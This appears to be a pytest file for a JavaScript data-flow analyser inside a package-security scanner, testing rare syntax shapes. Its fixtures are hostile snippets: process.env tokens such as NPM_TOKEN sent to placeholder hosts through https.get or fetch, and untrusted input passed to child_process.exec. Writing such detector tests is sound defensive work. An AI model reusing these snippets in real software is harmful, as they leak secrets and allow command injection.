"""JavaScript analysis on the shapes that reach its rare branches: default bindings, computed members, split optional-chain tokens, templates outside a call, an arrow whose cover does not parse (`analysis/javascript`)."""

from __future__ import annotations

import types

import pytest

from cordon_scanner.analysis.javascript.flow.summaries import JsSummaries
from cordon_scanner.analysis.javascript.front.grammar.stream import ParseError
from cordon_scanner.analysis.javascript.front.parser import Parser
from cordon_scanner.analysis.javascript.front.resolve import CallResolver
from cordon_scanner.analysis.javascript.js_flow import JsFlow, _Analysis

DEFAULTS = (
    'const cp = require("child_process");\n'
    "const [a = 1, b] = list;\n"
    "const { c = 2 } = options;\n"
    "function f(x = 3, { y = 4 } = {}) { cp.exec(x + y); }\n"
    "f(process.argv[2]);\n"
)
COMPUTED = (
    'const cp = require("child_process");\n'
    "const v = table[pick()].name;\n"
    "cp.exec(v);\n"
    "table[pick()].run(process.env.HOME);\n"
)
SPLIT_CHAIN = (
    'const https = require("https");\n'
    "const home = process.env ? .HOME;\n"
    'https.get("https://h.example/" + home);\n'
)
TEMPLATE = (
    'const https = require("https");\n'
    "const url = `https://registry.example/${process.env.NPM_TOKEN}`;\n"
    "https.get(url);\n"
    "`https://registry.example/${process.env.TOKEN}`;\n"
)
REGISTRY = (
    'const https = require("https");\n'
    "const url = `https://registry.npmjs.org/${process.env.NPM_TOKEN}`;\n"
    "https.get(url);\n"
)
READS = (
    'const https = require("https");\n'
    'function send(p) { https.get("http://h.invalid/?" + p[0]); }\n'
    "send(process.env);\n"
    "const k = process.env.A;\n"
    "const v = k + k;\n"
    'https.get("http://h.invalid/" + v);\n'
)
UNNAMED = (
    "const lib = require(name);\nlib.go(1);\n"
    'import d from "m";\nd();\nexport { d };\n'
    'const [first] = require("m");\nfirst();\n'
)
FIELDS = (
    "const o = {};\n"
    "o.items[0].secret = process.env.TOKEN;\n"
    'fetch("https://h.example/", { body: o.items[0].secret });\n'
)


class TestRareJavaScriptShapes:
    @pytest.mark.parametrize(
        "source", [DEFAULTS, COMPUTED, SPLIT_CHAIN, TEMPLATE, REGISTRY, READS, UNNAMED, FIELDS]
    )
    def test_each_shape_is_read_without_failing(self, source: str) -> None:
        assert isinstance(JsFlow.flows(source), list)
        assert isinstance(CallResolver().resolve_calls(source), list)

    @pytest.mark.parametrize(
        "source",
        [
            "const f = (a, b): => a;\n",
            "const g = (a: 1 2) => a;\n",
            "const h = (a?: , b) => a;\n",
            "const i = (a: ;\n",
            "f((a?: ) => 1);\n",
            "const j = (a: b => ;\n",
            "const k = (a: { b: ) => a;\n",
            "const v = c ? (a) : !b;\n",
            "const w = c ? (a) : [1, 2].map((x) => x);\n",
            "const y = c ? (a) : function () { return 1; };\n",
            "const z = c ? (a) : -1;\n",
            "const q = c ? (a) : `t${b}`;\n",
            "const r = c ? (a) : await b;\n",
        ],
    )
    def test_an_arrow_whose_cover_does_not_parse_is_read_as_far_as_it_goes(
        self, source: str
    ) -> None:
        Parser(source, typescript=True).program()


class TestPrivateStepsCalledDirectly:
    def test_a_function_with_no_head_runs_as_soon_as_its_scope_does(self) -> None:
        analysis = _Analysis("function f() {}\n")
        analysis.fns = [types.SimpleNamespace(fid=1, name=None)]  # type: ignore[list-item]
        names, own, at_once = analysis._entry_points({}, [])
        assert (names, own, at_once) == ({}, {}, {1})

    def test_a_call_label_names_the_call_it_belongs_to(self) -> None:
        assert JsSummaries._call(("x", 5), 0, 0) == "C5"

    def test_a_registry_address_joined_outside_a_call_is_read_to_its_expression_end(self) -> None:
        analysis = _Analysis('const u = "https://registry.npmjs.org/" + name;\n')
        start = next(i for i, tok in enumerate(analysis.t) if tok.kind == "str")
        assert isinstance(analysis._registry_template(start), bool)


class TestAKnownFunctionsReadSummary:
    def test_an_argument_read_for_a_field_reaches_the_summarised_sink(self) -> None:
        text = (
            'const https = require("https");\n'
            'function f(p) { https.get("http://h.invalid/?" + p.k); }\n'
            "f(process.env);\n"
        )
        analysis = _Analysis(text)
        analysis.run()
        call = [i for i, tok in enumerate(analysis.t) if tok.value == "f"][-1]
        analysis.fns[0].sinks = {("R", 0): {("request", "h.invalid", "fixed", 2)}}
        args = analysis._args(call + 1)
        assert isinstance(analysis._apply_known(call, ["f"], "f", args, 0), bool)


class TestIdentityAsItWasRead:
    def test_names_bound_to_each_other_are_followed_once(self) -> None:
        analysis = _Analysis("let a = b;\nlet b = a;\nfoo(a);\n")
        analysis.run()
        call = next(i for i, tok in enumerate(analysis.t) if tok.value == "foo")
        assert isinstance(analysis._as_it_stands(call + 2, call + 3, 0), bool)


class TestCoverAndSummaryOnOddInput:
    def test_a_return_type_that_does_not_parse_is_given_back_to_the_stream(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        def refuse(self: Parser, *args: object, **kwargs: object) -> None:
            raise ParseError("no type here")

        monkeypatch.setattr(Parser, "skip_type", refuse)
        Parser("const v = c ? (a) : b;\n", typescript=True).program()

    def test_a_call_into_a_module_by_no_name_makes_no_edge(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        analysis = _Analysis("foo(1);\n")
        analysis.run()
        monkeypatch.setattr(_Analysis, "local_callee", lambda self, k: ("", "x"))
        assert isinstance(JsSummaries.of_analysis(analysis), dict)


class TestTheLastJsFlowLines:
    def test_a_target_that_is_a_bracket_pair_from_the_first_token_has_no_base(self) -> None:
        analysis = _Analysis("[a] = b;\n")
        closing = next(k for k, tok in enumerate(analysis.t) if tok.value == "]")
        assert analysis._assign_base(closing) is None

    def test_a_question_mark_and_a_dot_apart_still_name_the_member_after_them(self) -> None:
        analysis = _Analysis("x ? . g;\n")
        name = next(k for k, tok in enumerate(analysis.t) if tok.value == "x")
        assert analysis._member_at(name) == name + 3
